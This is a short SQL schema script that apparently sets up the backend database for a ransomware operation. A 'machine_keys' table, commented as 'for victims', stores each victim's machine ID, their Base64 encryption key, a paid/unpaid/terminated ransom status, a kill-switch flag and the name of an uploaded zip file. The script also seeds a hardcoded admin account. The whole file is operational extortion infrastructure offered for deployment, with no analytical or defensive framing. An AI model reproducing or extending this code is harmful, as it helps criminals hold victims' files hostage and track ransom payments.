-- Drop tables if they exist to start fresh
DROP TABLE IF EXISTS machine_keys;
DROP TABLE IF EXISTS users;

-- Users table
CREATE TABLE users (
    id SERIAL PRIMARY KEY,
    username TEXT NOT NULL UNIQUE,
    password_hash TEXT NOT NULL
);

-- Machine Keys table (for victims)
CREATE TABLE machine_keys (
    key_id SERIAL PRIMARY KEY,                     -- Unique ID for each entry
    machine_id VARCHAR(255) NOT NULL UNIQUE,       -- Victim's unique machine ID (UUID)
    encryption_key TEXT NOT NULL,                  -- Victim's encryption key (Base64 encoded)
    received_date TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP, -- When the key was received
    status VARCHAR(50) DEFAULT 'unpaid',           -- Status: 'unpaid', 'paid', 'terminated'
    stop_signal INT DEFAULT 0,                     -- Kill switch: 0 = run, 1 = stop
    zip_filename VARCHAR(300)                      -- Filename of the uploaded zip file
);

-- Insert your hardcoded admin user
-- Remember to replace the hash with the one you generate using generateHash.js
INSERT INTO users (username, password_hash)
VALUES ('admin', '$2b$10$YOUR_GENERATED_BCRYPT_HASH_HERE');
